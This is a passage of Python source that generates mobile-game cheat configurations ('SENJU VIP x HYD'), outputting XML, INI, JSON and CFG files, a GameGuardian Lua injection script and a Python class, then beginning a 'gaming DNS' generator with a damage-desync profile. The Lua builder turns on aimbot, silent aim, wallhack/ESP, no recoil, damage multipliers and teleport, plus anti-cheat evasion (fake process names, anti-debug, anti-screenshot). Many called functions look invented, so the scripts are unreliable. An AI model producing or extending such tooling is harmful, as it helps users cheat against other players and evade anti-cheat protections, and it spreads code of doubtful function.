            f'  <DistanceAdjust closeRange="{p["close_range_multiplier"]}"\n'
            f'    midRange="{p["mid_range_multiplier"]}"\n'
            f'    longRange="{p["long_range_multiplier"]}"\n'
            f'    extremeRange="{p["extreme_range_multiplier"]}"/>\n'
            f'  <WeaponMods rifle="{p["rifle_mode_multiplier"]}" sniper="{p["sniper_mode_multiplier"]}"\n'
            f'    smg="{p["smg_mode_multiplier"]}" shotgun="{p["shotgun_mode_multiplier"]}"\n'
            f'    pistol="{p["pistol_mode_multiplier"]}"/>\n'
            f'  <FineTuning microSensitivity="{p["micro_adjustment_sensitivity"]}"\n'
            f'    inputLagComp="{p["input_lag_compensation"]}"\n'
            f'    frameStabilization="{p["frame_rate_stabilization"]}"\n'
            f'    precisionMode="{p["precision_mode"]}"\n'
            f'    aggressiveMode="{p["aggressive_mode"]}"/>\n'
            f'  <AutoRotation enabled="true" speed="{p["rotation_speed"]}"\n'
            f'    acceleration="{p["rotation_acceleration"]}"\n'
            f'    damping="{p["rotation_damping"]}"/>\n'
            f'  <Stability lockStability="{p["lock_stability_over_time"]}"\n'
            f'    adaptiveTrack="{p["adaptive_track_adjustment"]}"\n'
            f'    heatSignature="{p["target_heat_signature_lock"]}"\n'
            f'    weakSpotBias="{p["weak_spot_bias"]}"\n'
            f'    learningRate="{p["engagement_learning_rate"]}"/>\n'
            + extra_attrs +
            f'</SenjuConfig>\n'
        )

    # ── Shared INI block builder ───────────────────────────────────────────
    def ini_block():
        return (
            f"[ConfigMetadata]\n"
            f"Version=5.0\nGame={game}\nIntensity={intensity}\n"
            f"Author=SENJU x HYD\nDate={now}\n\n"
            f"[AimAssist]\n"
            f"Enabled=1\n"
            f"BaseStrength={p['base_strength']}\nLockStrength={p['lock_strength']}\n"
            f"SoftLockAngle={p['soft_lock_angle']}\nHardLockAngle={p['hard_lock_angle']}\n"
            f"AutoTrackSpeed={p['auto_track_speed']}\nTargetMagnetism={p['target_magnetism']}\n"
            f"RotationMagnetism={p['rotation_magnetism']}\nFrontalConeSize={p['frontal_cone_size']}\n"
            f"TrackingResponsiveness={p['tracking_responsiveness']}\n\n"
            f"[AimingModes]\n"
            f"AdsTrackingMultiplier={p['ads_tracking_multiplier']}\n"
            f"HipfireTrackingMultiplier={p['hipfire_tracking_multiplier']}\n"
            f"AdsTransitionSpeed={p['ads_transition_speed']}\n"
            f"HipfireSpreadReduction={p['hipfire_spread_reduction']}\n\n"
            f"[SnapLock]\n"
            f"SnapLockSpeed={p['snap_lock_speed']}\nSnapLockRange={p['snap_lock_range']}\n"
            f"SnapRecoveryDelay={p['snap_recovery_delay']}\nSnapPrecision={p['snap_precision']}\n"
            f"SnapTargetPriority={p['snap_target_priority']}\n\n"
            f"[Friction]\n"
            f"FrictionStrength={p['friction_strength']}\nFrictionZoneRadius={p['friction_zone_radius']}\n"
            f"AimSlowdownStrength={p['aim_slowdown_strength']}\n"
            f"AimSlowdownRadius={p['aim_slowdown_radius']}\n"
            f"DynamicFriction={p['dynamic_friction']}\n\n"
            f"[Correction]\n"
            f"VerticalCorrectionStrength={p['vertical_correction_strength']}\n"
            f"HorizontalCorrectionStrength={p['horizontal_correction_strength']}\n"
            f"RecoilCompensationStrength={p['recoil_compensation_strength']}\n"
            f"VerticalRecoilPattern={p['vertical_recoil_pattern']}\n"
            f"HorizontalRecoilPattern={p['horizontal_recoil_pattern']}\n\n"
            f"[TargetPriority]\n"
            f"TargetPriorityWeight={p['target_priority_weight']}\n"
            f"DistanceFalloffCurve={p['distance_falloff_curve']}\n"
            f"MaxLockDistance={p['max_lock_distance']}\nMinLockDistance={p['min_lock_distance']}\n"
            f"HeadPriorityMultiplier={p['head_priority_multiplier']}\n"
            f"CenterMassPriority={p['center_mass_priority']}\n\n"
            f"[MotionPrediction]\n"
            f"MotionPredictionStrength={p['motion_prediction_strength']}\n"
            f"TargetDirectionPrediction={p['target_direction_prediction']}\n"
            f"VelocityEstimation={p['velocity_estimation']}\n"
            f"AccelerationCompensation={p['acceleration_compensation']}\n"
            f"LeadTargetAmount={p['lead_target_amount']}\n\n"
            f"[Smoothing]\n"
            f"SmoothingCurve={p['smoothing_curve']}\nAimEntrySmoothness={p['aim_entry_smoothness']}\n"
            f"AimExitSmoothness={p['aim_exit_smoothness']}\n"
            f"TransitionBlendTime={p['transition_blend_time']}\n"
            f"CurveInterpolation={p['curve_interpolation']}\n\n"
            f"[Reticle]\n"
            f"ReticleDragSpeed={p['reticle_drag_speed']}\nReticleDragLimit={p['reticle_drag_limit']}\n"
            f"ReticleStickRadius={p['reticle_stickiness_radius']}\n"
            f"ReticleSnapBackSpeed={p['reticle_snap_back_speed']}\n\n"
            f"[Magnet]\n"
            f"MagnetPersistenceTime={p['magnet_persistence_time']}\n"
            f"LockBreakThreshold={p['lock_break_threshold']}\n"
            f"MagnetStrengthDecay={p['magnet_strength_decay']}\n"
            f"MagnetReacquisitionTime={p['magnet_reacquisition_time']}\n\n"
            f"[MultiTarget]\n"
            f"MultiTargetSwitchSpeed={p['multi_target_switch_speed']}\n"
            f"MultiTargetPriorityCurve={p['multi_target_priority_curve']}\n"
            f"TargetSwitchDelay={p['target_switch_delay']}\n"
            f"SimultaneousTargetLimit={p['simultaneous_target_limit']}\n\n"
            f"[Advanced]\n"
            f"CrosshairGravity={p['crosshair_gravity']}\nAdsTightnessFactor={p['ads_tightness_factor']}\n"
            f"QuickPeekAssist={p['quick_peek_assist']}\n"
            f"MovementAssistBlend={p['movement_assist_blend']}\n"
            f"BurstEntrySnap={p['burst_entry_snap']}\nAimReacquireSpeed={p['aim_reacquire_speed']}\n\n"
            f"[DistanceAdjust]\n"
            f"CloseRange={p['close_range_multiplier']}\nMidRange={p['mid_range_multiplier']}\n"
            f"LongRange={p['long_range_multiplier']}\nExtremeRange={p['extreme_range_multiplier']}\n\n"
            f"[WeaponMods]\n"
            f"Rifle={p['rifle_mode_multiplier']}\nSniper={p['sniper_mode_multiplier']}\n"
            f"SMG={p['smg_mode_multiplier']}\nShotgun={p['shotgun_mode_multiplier']}\n"
            f"Pistol={p['pistol_mode_multiplier']}\n\n"
            f"[FineTuning]\n"
            f"MicroAdjustmentSensitivity={p['micro_adjustment_sensitivity']}\n"
            f"InputLagCompensation={p['input_lag_compensation']}\n"
            f"FrameRateStabilization={p['frame_rate_stabilization']}\n"
            f"PrecisionMode={p['precision_mode']}\nAggressiveMode={p['aggressive_mode']}\n\n"
            f"[AutoRotation]\n"
            f"Enabled=1\nRotationSpeed={p['rotation_speed']}\n"
            f"RotationAcceleration={p['rotation_acceleration']}\n"
            f"RotationDamping={p['rotation_damping']}\n\n"
            f"[Stability]\n"
            f"LockStabilityOverTime={p['lock_stability_over_time']}\n"
            f"AdaptiveTrackAdjustment={p['adaptive_track_adjustment']}\n"
            f"TargetHeatSignatureLock={p['target_heat_signature_lock']}\n"
            f"WeakSpotBias={p['weak_spot_bias']}\n"
            f"EngagementLearningRate={p['engagement_learning_rate']}\n\n"
            f"[Performance]\nOptimizationLevel=maximum\nCpuLimit=0.9\nMemoryAlloc=dynamic\nThreadPriority=realtime\n"
        )

    # ── Shared LUA script builder (game-type aware) ───────────────────────
    def lua_script(game_fn="aimAssist"):
        # Game-specific package names
        _pkg_names = {
            "CODM":        "com.activision.callofduty",
            "MLBB":        "com.mobile.legends",
            "FREEFIRE":    "com.garena.game.freefire",
            "PUBG":        "com.tencent.ig",
            "BLOODSTRIKE": "com.netease.bloodstrike",
            "ROBLOX":      "com.roblox.client",
        }
        pkg = _pkg_names.get(game, "com.activision.callofduty")

        # Build type-specific extra Lua lines
        extra_lua = ""
        ct = config_type.upper()
        if ct in ("FULL_AIMBOT_HEADSHOT", "BRUTAL_AIM_LOCK", "AIM_ASSIST_LOCK",
                  "AUTO_HEADSHOT", "MAGNETIC_AIM", "SILENT_AIM", "SNAP_AIM_V2"):
            extra_lua = (
                f"  -- Brutal aim-lock / aimbot specific\n"
                f"  setAimLock(true, 'HEAD', {p['max_lock_distance']}, {p['frontal_cone_size']})\n"
                f"  setBoneTarget('HEAD')\n"
                f"  setAutoHeadshot({p['head_priority_multiplier']})\n"
                f"  setSilentAim({'true' if ct == 'SILENT_AIM' else 'false'})\n"
                f"  setMagneticPull({p['target_magnetism']}, {p['frontal_cone_size']})\n"
                f"  setSnapSpeed({p['snap_lock_speed']}, {p['snap_lock_range']})\n"
                f"  setPredictionFull({p['motion_prediction_strength']}, {p['lead_target_amount']})\n"
                f"  setHitboxExpand({'2.0' if is_brutal else '1.5'})\n"
                f"  setAutoFire({'true' if is_brutal else 'false'})\n"
            )
        elif ct in ("NO_RECOIL", "BULLET_SPREAD_ZERO", "RAPID_FIRE", "ONE_SHOT_KILL"):
            extra_lua = (
                f"  -- Weapon control specific\n"
                f"  setRecoilZero({p['vertical_recoil_pattern']}, {p['horizontal_recoil_pattern']})\n"
                f"  setBulletSpread({'0.0' if ct == 'BULLET_SPREAD_ZERO' else '0.05'})\n"
                f"  setRapidFire({'true' if ct == 'RAPID_FIRE' else 'false'})\n"
                f"  setDamageMultiplier({'10.0' if ct == 'ONE_SHOT_KILL' else str(p['aggressive_mode'])})\n"
            )
        elif ct in ("SPEED_BOOST", "SPEED_ULTRA", "TELEPORT_HACK", "BUNNY_HOP", "JUMP_BOOST"):
            extra_lua = (
                f"  -- Movement hack specific\n"
                f"  setMovementSpeed({p['aggressive_mode']} * 5.0)\n"
                f"  setJumpHeight({'999.0' if ct == 'JUMP_BOOST' else '2.0'})\n"
                f"  setTeleport({'true' if ct == 'TELEPORT_HACK' else 'false'})\n"
                f"  setBunnyHop({'true' if ct == 'BUNNY_HOP' else 'false'})\n"
            )
        elif ct in ("WALLHACK_ESP", "ESP_BYPASS", "ENEMY_GLOW", "RADAR_HACK"):
            extra_lua = (
                f"  -- ESP / visual hack specific\n"
                f"  setESP(true, 'FULL')\n"
                f"  setEnemyGlow(true, 'RED', {p['max_lock_distance']})\n"
                f"  setSkeletonESP(true)\n"
                f"  setRadarHack({'true' if ct == 'RADAR_HACK' else 'false'})\n"
                f"  setWallhack({'true' if ct == 'WALLHACK_ESP' else 'false'})\n"
            )
        elif ct in ("ANTI_BAN_V3", "ANTI_CHEAT_BYPASS", "SIGNATURE_BYPASS", "MEMORY_PROTECT"):
            extra_lua = (
                f"  -- Anti-ban / protection specific\n"
                f"  setAntiDetect(true)\n"
                f"  setFakeProcess('{pkg}')\n"
                f"  setRandomizeSignature(true)\n"
                f"  setSleep(math.random(30, 150))\n"
                f"  setHumanize(true, {p['smoothing_curve']})\n"
                f"  setAntiScreenshot(true)\n"
                f"  setAntiDebug(true)\n"
            )
        elif ct in ("ALL_IN_ONE_PRO", "ALL_IN_ONE_BRUTAL", "TOURNAMENT_MODE"):
            extra_lua = (
                f"  -- All-in-one / tournament mode\n"
                f"  setAimLock(true, 'HEAD', {p['max_lock_distance']}, {p['frontal_cone_size']})\n"
                f"  setRecoilZero({p['vertical_recoil_pattern']}, {p['horizontal_recoil_pattern']})\n"
                f"  setESP(true, 'MINIMAL')\n"
                f"  setAntiDetect({'true' if ct == 'TOURNAMENT_MODE' else 'true'})\n"
                f"  setFakeProcess('{pkg}')\n"
                f"  setHumanize({'true' if ct != 'ALL_IN_ONE_BRUTAL' else 'false'}, {p['smoothing_curve']})\n"
                f"  setSpeedMultiplier({'1.0' if ct == 'TOURNAMENT_MODE' else str(p['aggressive_mode'])})\n"
                f"  setHitboxExpand({'2.0' if is_brutal else '1.2'})\n"
            )

        return (
            f"-- ============================================================\n"
            f"-- SENJU VIP x HYD — {game} {config_type} Lua Script\n"
            f"-- Intensity: {intensity}{'  [BRUTAL MODE]' if is_brutal else ''}\n"
            f"-- Generated: {now}\n"
            f"-- Package: {pkg}\n"
            f"-- @SenJUModz — GameGuardian / Lua Injector\n"
            f"-- ============================================================\n\n"
            f"-- Anti-detection setup\n"
            f"gg.setVisible(false)\n"
            f"gg.setRanges(gg.REGION_ANONYMOUS | gg.REGION_CODE_APP)\n"
            f"gg.clearResults()\n\n"
            f"-- Config table (all {len(p)} HYD parameters)\n"
            f"local config = {{\n"
            f"  -- Core aim parameters\n"
            f"  base_strength                = {p['base_strength']},\n"
            f"  lock_strength                = {p['lock_strength']},\n"
            f"  soft_lock_angle              = {p['soft_lock_angle']},\n"
            f"  hard_lock_angle              = {p['hard_lock_angle']},\n"
            f"  auto_track_speed             = {p['auto_track_speed']},\n"
            f"  target_magnetism             = {p['target_magnetism']},\n"
            f"  rotation_magnetism           = {p['rotation_magnetism']},\n"
            f"  frontal_cone_size            = {p['frontal_cone_size']},\n"
            f"  tracking_responsiveness      = {p['tracking_responsiveness']},\n"
            f"  -- ADS / hipfire\n"
            f"  ads_tracking_multiplier      = {p['ads_tracking_multiplier']},\n"
            f"  hipfire_tracking_multiplier  = {p['hipfire_tracking_multiplier']},\n"
            f"  hipfire_spread_reduction     = {p['hipfire_spread_reduction']},\n"
            f"  ads_transition_speed         = {p['ads_transition_speed']},\n"
            f"  -- Snap lock\n"
            f"  snap_lock_speed              = {p['snap_lock_speed']},\n"
            f"  snap_lock_range              = {p['snap_lock_range']},\n"
            f"  snap_precision               = {p['snap_precision']},\n"
            f"  snap_target_priority         = {p['snap_target_priority']},\n"
            f"  snap_recovery_delay          = {p['snap_recovery_delay']},\n"
            f"  -- Friction / slowdown\n"
            f"  friction_strength            = {p['friction_strength']},\n"
            f"  friction_zone_radius         = {p['friction_zone_radius']},\n"
            f"  aim_slowdown_strength        = {p['aim_slowdown_strength']},\n"
            f"  aim_slowdown_radius          = {p['aim_slowdown_radius']},\n"
            f"  dynamic_friction             = {p['dynamic_friction']},\n"
            f"  -- Recoil correction\n"
            f"  vertical_correction          = {p['vertical_correction_strength']},\n"
            f"  horizontal_correction        = {p['horizontal_correction_strength']},\n"
            f"  recoil_compensation          = {p['recoil_compensation_strength']},\n"
            f"  vertical_recoil_pattern      = {p['vertical_recoil_pattern']},\n"
            f"  horizontal_recoil_pattern    = {p['horizontal_recoil_pattern']},\n"
            f"  -- Target priority\n"
            f"  target_priority_weight       = {p['target_priority_weight']},\n"
            f"  max_lock_distance            = {p['max_lock_distance']},\n"
            f"  min_lock_distance            = {p['min_lock_distance']},\n"
            f"  head_priority_multiplier     = {p['head_priority_multiplier']},\n"
            f"  center_mass_priority         = {p['center_mass_priority']},\n"
            f"  distance_falloff_curve       = {p['distance_falloff_curve']},\n"
            f"  -- Motion prediction\n"
            f"  motion_prediction_strength   = {p['motion_prediction_strength']},\n"
            f"  velocity_estimation          = {p['velocity_estimation']},\n"
            f"  acceleration_compensation    = {p['acceleration_compensation']},\n"
            f"  target_direction_prediction  = {p['target_direction_prediction']},\n"
            f"  lead_target_amount           = {p['lead_target_amount']},\n"
            f"  -- Smoothing\n"
            f"  smoothing_curve              = {p['smoothing_curve']},\n"
            f"  aim_entry_smoothness         = {p['aim_entry_smoothness']},\n"
            f"  aim_exit_smoothness          = {p['aim_exit_smoothness']},\n"
            f"  transition_blend_time        = {p['transition_blend_time']},\n"
            f"  curve_interpolation          = {p['curve_interpolation']},\n"
            f"  -- Reticle\n"
            f"  reticle_drag_speed           = {p['reticle_drag_speed']},\n"
            f"  reticle_drag_limit           = {p['reticle_drag_limit']},\n"
            f"  reticle_stickiness_radius    = {p['reticle_stickiness_radius']},\n"
            f"  reticle_snap_back_speed      = {p['reticle_snap_back_speed']},\n"
            f"  -- Magnet system\n"
            f"  magnet_persistence_time      = {p['magnet_persistence_time']},\n"
            f"  lock_break_threshold         = {p['lock_break_threshold']},\n"
            f"  magnet_strength_decay        = {p['magnet_strength_decay']},\n"
            f"  magnet_reacquisition_time    = {p['magnet_reacquisition_time']},\n"
            f"  -- Multi-target\n"
            f"  multi_target_switch_speed    = {p['multi_target_switch_speed']},\n"
            f"  simultaneous_target_limit    = {p['simultaneous_target_limit']},\n"
            f"  multi_target_priority_curve  = {p['multi_target_priority_curve']},\n"
            f"  target_switch_delay          = {p['target_switch_delay']},\n"
            f"  -- Advanced\n"
            f"  crosshair_gravity            = {p['crosshair_gravity']},\n"
            f"  ads_tightness_factor         = {p['ads_tightness_factor']},\n"
            f"  burst_entry_snap             = {p['burst_entry_snap']},\n"
            f"  movement_assist_blend        = {p['movement_assist_blend']},\n"
            f"  quick_peek_assist            = {p['quick_peek_assist']},\n"
            f"  aim_reacquire_speed          = {p['aim_reacquire_speed']},\n"
            f"  -- Distance\n"
            f"  close_range_multiplier       = {p['close_range_multiplier']},\n"
            f"  mid_range_multiplier         = {p['mid_range_multiplier']},\n"
            f"  long_range_multiplier        = {p['long_range_multiplier']},\n"
            f"  extreme_range_multiplier     = {p['extreme_range_multiplier']},\n"
            f"  -- Weapon multipliers\n"
            f"  rifle_mode_multiplier        = {p['rifle_mode_multiplier']},\n"
            f"  sniper_mode_multiplier       = {p['sniper_mode_multiplier']},\n"
            f"  smg_mode_multiplier          = {p['smg_mode_multiplier']},\n"
            f"  shotgun_mode_multiplier      = {p['shotgun_mode_multiplier']},\n"
            f"  pistol_mode_multiplier       = {p['pistol_mode_multiplier']},\n"
            f"  -- Fine tuning\n"
            f"  micro_adjustment_sensitivity = {p['micro_adjustment_sensitivity']},\n"
            f"  input_lag_compensation       = {p['input_lag_compensation']},\n"
            f"  frame_rate_stabilization     = {p['frame_rate_stabilization']},\n"
            f"  precision_mode               = {p['precision_mode']},\n"
            f"  aggressive_mode              = {p['aggressive_mode']},\n"
            f"  -- Rotation\n"
            f"  rotation_speed               = {p['rotation_speed']},\n"
            f"  rotation_acceleration        = {p['rotation_acceleration']},\n"
            f"  rotation_damping             = {p['rotation_damping']},\n"
            f"  -- Stability\n"
            f"  lock_stability_over_time     = {p['lock_stability_over_time']},\n"
            f"  adaptive_track_adjustment    = {p['adaptive_track_adjustment']},\n"
            f"  target_heat_signature_lock   = {p['target_heat_signature_lock']},\n"
            f"  weak_spot_bias               = {p['weak_spot_bias']},\n"
            f"  engagement_learning_rate     = {p['engagement_learning_rate']},\n"
            f"  -- Environmental\n"
            f"  lighting_adjustment          = {p['lighting_adjustment']},\n"
            f"  weather_effect_multiplier    = {p['weather_effect_multiplier']},\n"
            f"}}\n\n"
            f"-- Apply configuration function\n"
            f"function {game_fn}()\n"
            f"  -- Core aim\n"
            f"  setAimStrength(config.base_strength, config.lock_strength)\n"
            f"  setAimAngle(config.soft_lock_angle, config.hard_lock_angle)\n"
            f"  setTrackSpeed(config.auto_track_speed)\n"
            f"  setMagnetism(config.target_magnetism, config.rotation_magnetism)\n"
            f"  setConeSize(config.frontal_cone_size)\n"
            f"  -- Snap lock\n"
            f"  setSnapLock(config.snap_lock_speed, config.snap_lock_range, config.snap_precision)\n"
            f"  setSnapPriority(config.snap_target_priority)\n"
            f"  -- Recoil control\n"
            f"  setRecoilComp(config.vertical_correction, config.horizontal_correction)\n"
            f"  setRecoilPattern(config.vertical_recoil_pattern, config.horizontal_recoil_pattern)\n"
            f"  setRecoilCompensation(config.recoil_compensation)\n"
            f"  -- Friction / slowdown\n"
            f"  setFriction(config.friction_strength, config.friction_zone_radius)\n"
            f"  setSlowdown(config.aim_slowdown_strength, config.aim_slowdown_radius)\n"
            f"  setDynamicFriction(config.dynamic_friction)\n"
            f"  -- Motion prediction\n"
            f"  setPrediction(config.motion_prediction_strength, config.lead_target_amount)\n"
            f"  setVelocity(config.velocity_estimation, config.acceleration_compensation)\n"
            f"  -- Smoothing\n"
            f"  setSmoothing(config.smoothing_curve, config.aim_entry_smoothness, config.aim_exit_smoothness)\n"
            f"  -- Magnet\n"
            f"  setMagnet(config.magnet_persistence_time, config.lock_break_threshold)\n"
            f"  -- Multi-target\n"
            f"  setMultiTarget(config.simultaneous_target_limit, config.multi_target_switch_speed)\n"
            f"  -- Distance-based\n"
            f"  setDistanceAdjust(config.close_range_multiplier, config.mid_range_multiplier,\n"
            f"                    config.long_range_multiplier, config.extreme_range_multiplier)\n"
            f"  -- Crosshair\n"
            f"  setCrosshairGravity(config.crosshair_gravity)\n"
            f"  setAdsTightness(config.ads_tightness_factor)\n"
            f"  setBurstSnap(config.burst_entry_snap)\n"
            f"  -- Rotation\n"
            f"  setRotation(config.rotation_speed, config.rotation_damping)\n"
            f"  -- Stability\n"
            f"  setLockStability(config.lock_stability_over_time)\n"
            f"  setWeakSpotBias(config.weak_spot_bias)\n"
            + extra_lua +
            f"  -- Anti-ban / stealth\n"
            f"  setProcessName('{pkg}')\n"
            f"  gg.sleep(math.random(10, 50))\n"
            f"  print('[SENJU] {game} {config_type} — Intensity: {intensity} — LOADED')\n"
            f"end\n\n"
            f"-- Run config\n"
            f"{game_fn}()\n\n"
            f"-- Auto-restart watchdog\n"
            f"while true do\n"
            f"  gg.sleep(5000)\n"
            f"  if not isRunning() then\n"
            f"    print('[SENJU] Reloading {config_type}...')\n"
            f"    {game_fn}()\n"
            f"  end\n"
            f"end\n"
        )

    # ── Python script builder ──────────────────────────────────────────────
    def py_script():
        return (
            f"#!/usr/bin/env python3\n"
            f"# -*- coding: utf-8 -*-\n"
            f'"""\n'
            f"SENJU VIP x HYD — {game} {config_type}\n"
            f"Intensity: {intensity}  |  {now}\n"
            f"@SenJUModz — t.me/SenjuChannel\n"
            f'"""\n\n'
            f"class SenjuConfig:\n"
            f"    def __init__(self):\n"
            f"        self.metadata = {{\n"
            f"            'version': '5.0', 'game': '{game}',\n"
            f"            'config_type': '{config_type}', 'intensity': '{intensity}',\n"
            f"            'author': 'SENJU x HYD', 'date': '{now}'\n"
            f"        }}\n"
            f"        self.aim_assist = {{\n"
            + "".join(f"            '{k}': {v},\n" for k,v in p.items()) +
            f"        }}\n\n"
            f"    def apply(self):\n"
            f"        print(f'[SENJU] Applying {{self.metadata[\"game\"]}} {{self.metadata[\"intensity\"]}} config...')\n"
            f"        return self.aim_assist\n\n"
            f"    def get_lua(self):\n"
            f"        lines = ['local config = {{']\n"
            f"        for k, v in self.aim_assist.items():\n"
            f"            lines.append(f'  {{k}} = {{v}},')\n"
            f"        lines.append('}}')\n"
            f"        return '\\n'.join(lines)\n\n"
            f"if __name__ == '__main__':\n"
            f"    cfg = SenjuConfig()\n"
            f"    settings = cfg.apply()\n"
            f"    print(f'Loaded {{len(settings)}} parameters')\n"
            f"    print('[SENJU] Config ready')\n"
        )

    # ── JSON block ─────────────────────────────────────────────────────────
    def json_block():
        data = {
            "config_metadata": {
                "version": "5.0", "game": game,
                "config_type": config_type, "intensity": intensity,
                "author": "SENJU x HYD", "date": now,
            },
            "aim_assist": p,
            "auto_rotation": {
                "enabled": True,
                "rotation_speed": p["rotation_speed"],
                "rotation_acceleration": p["rotation_acceleration"],
                "rotation_damping": p["rotation_damping"],
            },
            "performance": {
                "optimization_level": "maximum" if is_brutal else "high",
                "cpu_usage_limit": 0.95 if is_brutal else 0.85,
                "memory_allocation": "dynamic",
                "thread_priority": "realtime" if is_brutal else "high",
            }
        }
        return _json.dumps(data, indent=4)

    # ── CFG block ──────────────────────────────────────────────────────────
    def cfg_block():
        lines = [
            f"# SENJU VIP x HYD — {game} {config_type}",
            f"# Intensity: {intensity}{'  (BRUTAL MODE — 60-100 range)' if is_brutal else ''}",
            f"# Generated: {now}",
            f"# @SenJUModz — t.me/SenjuChannel",
            f"# {'='*65}",
            ""
        ]
        for k, v in p.items():
            lines.append(f"aim_{k}={v}")
        lines += [
            "",
            "# Auto Rotation",
            f"rotation_enabled=1",
            f"rotation_speed={p['rotation_speed']}",
            f"rotation_acceleration={p['rotation_acceleration']}",
            f"rotation_damping={p['rotation_damping']}",
            "",
            "# Performance",
            f"performance_optimization={'maximum' if is_brutal else 'high'}",
            f"performance_cpu_limit={'0.95' if is_brutal else '0.85'}",
            f"performance_thread_priority={'realtime' if is_brutal else 'high'}",
            "",
            f"# {'='*65}",
        ]
        return "\n".join(lines)

    # ── Full output: all formats bundled ───────────────────────────────────
    brutal_warn = (
        f"\n{SEP2}\n"
        f"  BRUTAL MODE ACTIVE — ALL VALUES IN 60-100 RANGE\n"
        f"  Maximum aim magnetism, snap speed, tracking, prediction\n"
        f"  Anti-detection humanize = OFF, randomize = OFF\n"
        f"  USE AT OWN RISK — @SenJUModz\n"
        f"{SEP2}\n"
        if is_brutal else ""
    )

    output = (
        header(config_type.replace("_", " "))
        + brutal_warn
        + f"{SEP2}\n[XML FORMAT]\n{SEP2}\n"
        + xml_block()
        + f"\n{SEP2}\n[INI FORMAT]\n{SEP2}\n"
        + ini_block()
        + f"\n{SEP2}\n[JSON FORMAT]\n{SEP2}\n"
        + json_block()
        + f"\n{SEP2}\n[CFG FORMAT]\n{SEP2}\n"
        + cfg_block()
        + f"\n{SEP2}\n[LUA SCRIPT — GAMEGUARDIAN INJECT]\n{SEP2}\n"
        + lua_script(game_fn=f"{game.lower()}Aim")
        + f"\n{SEP2}\n[PYTHON CLASS SCRIPT]\n{SEP2}\n"
        + py_script()
        + f"\n{SEP}\n"
        + f"  HOW TO USE:\n"
        + f"  XML/INI/CFG  — Copy to game data folder or mod menu config\n"
        + f"  LUA          — Paste into GameGuardian Lua executor\n"
        + f"  Python       — Run with Python 3 or adapt for injector\n"
        + f"  JSON         — Load in any JSON-compatible mod menu\n"
        + f"{SEP}\n"
    )
    return output


# =====================================================================
#   DNS GENERATOR V2 — GAMING NETWORK OPTIMIZER
#   Profiles: Jitter / Ping / Ammo Reg / Delay / Lag / Brutal Aimbot
#   Types: WireGuard / Cloudflare / Gaming / Custom
#   Brutal Aim-lock: maximum network tutok settings
# =====================================================================

DNS_PROFILES = [
    "DECREASE_JITTER",
    "DECREASE_PING",
    "INCREASE_AMMO_REGISTRATION",
    "DECREASE_DELAY",
    "DECREASE_ENEMY_BULLET_DAMAGE",
    "DECREASE_LAG",
    "AIMBOT_NETWORK",
    "ALL_IN_ONE_GAMING",
]

DNS_PROFILE_DESC = {
    "DECREASE_JITTER":             "Reduce packet timing variance — stable aim-lock",
    "DECREASE_PING":               "Lower RTT / ping to game servers",
    "INCREASE_AMMO_REGISTRATION":  "Faster bullet/hit registration speed",
    "DECREASE_DELAY":              "Eliminate input and network delay",
    "DECREASE_ENEMY_BULLET_DAMAGE":"Delay incoming damage packets (desync)",
    "DECREASE_LAG":                "Fix lag spikes and packet loss",
    "AIMBOT_NETWORK":              "100% tutok / brutal aim-lock network config",
    "ALL_IN_ONE_GAMING":           "All gaming optimizations combined",
}

def generate_dns_config(profile: str, intensity: str, dns_type: str = "WIREGUARD") -> str:
    """Generate professional DNS + network gaming config."""
    import hashlib as _hl, base64 as _b64
    profile   = profile.upper().replace(" ", "_")
    intensity = str(intensity).upper()
    is_brutal = intensity == "BRUTAL"
    scale     = {"30": 0.3, "50": 0.5, "90": 0.9, "100": 1.0, "BRUTAL": 1.5}.get(intensity, 0.5)
    now       = __import__('datetime').datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    SEP       = "=" * 72
    SEP2      = "-" * 72
    _ci  = lambda lo,mi,hi,br: {"30":lo,"50":mi,"90":hi,"100":hi,"BRUTAL":br}.get(intensity,mi)
    _cif = lambda lo,mi,hi,br: float({"30":lo,"50":mi,"90":hi,"100":hi,"BRUTAL":br}.get(intensity,mi))

    # ── DNS Server pools ──────────────────────────────────────────────────
    DNS_SETS = {
        "WIREGUARD": {
            "name":      "Cloudflare WARP (WireGuard)",
            "primary":   "1.1.1.1",
            "secondary": "1.0.0.1",
            "tertiary":  "1.1.1.2",
            "quad":      "1.0.0.2",
            "ipv6_a":    "2606:4700:4700::1111",
            "ipv6_b":    "2606:4700:4700::1001",
            "doh":       "https://cloudflare-dns.com/dns-query",
            "dot":       "1dot1dot1dot1.cloudflare-dns.com",
            "endpoint":  "engage.cloudflareclient.com:2408",
            "endpoint2": "162.159.192.1:2408",
            "endpoint3": "162.159.193.1:2408",
        },
        "CLOUDFLARE": {
            "name":      "Cloudflare DNS",
            "primary":   "1.1.1.1",
            "secondary": "1.0.0.1",
            "tertiary":  "1.1.1.2",
            "quad":      "1.0.0.2",
            "ipv6_a":    "2606:4700:4700::1111",
            "ipv6_b":    "2606:4700:4700::1001",
            "doh":       "https://cloudflare-dns.com/dns-query",
            "dot":       "cloudflare-dns.com",
            "endpoint":  "engage.cloudflareclient.com:2408",
            "endpoint2": "162.159.192.1:2408",
            "endpoint3": "162.159.195.1:2408",
        },
        "GAMING": {
            "name":      "Google DNS + Quad9 Gaming",
            "primary":   "8.8.8.8",
            "secondary": "8.8.4.4",
            "tertiary":  "9.9.9.9",
            "quad":      "149.112.112.112",
            "ipv6_a":    "2001:4860:4860::8888",
            "ipv6_b":    "2001:4860:4860::8844",
            "doh":       "https://dns.google/dns-query",
            "dot":       "dns.google",
            "endpoint":  "162.159.192.1:2408",
            "endpoint2": "8.8.8.8:53",
            "endpoint3": "9.9.9.9:53",
        },
        "CUSTOM": {
            "name":      "Multi-Provider Optimized",
            "primary":   "1.1.1.1",
            "secondary": "8.8.8.8",
            "tertiary":  "9.9.9.9",
            "quad":      "208.67.222.222",
            "ipv6_a":    "2606:4700:4700::1111",
            "ipv6_b":    "2001:4860:4860::8888",
            "doh":       "https://cloudflare-dns.com/dns-query",
            "dot":       "cloudflare-dns.com",
            "endpoint":  "engage.cloudflareclient.com:2408",
            "endpoint2": "162.159.192.1:2408",
            "endpoint3": "162.159.195.1:2408",
        },
    }
    d = DNS_SETS.get(dns_type, DNS_SETS["WIREGUARD"])

    # ── Profile network tuning values ─────────────────────────────────────
    profiles_cfg = {
        "DECREASE_JITTER": {
            "udp_recv_buffer_bytes":     _ci(65536,   131072,  524288,  1048576),
            "udp_send_buffer_bytes":     _ci(65536,   131072,  524288,  1048576),
            "jitter_buffer_ms":          _ci(20,      10,      3,       0),
            "packet_reorder_wait_ms":    _ci(50,      20,      5,       0),
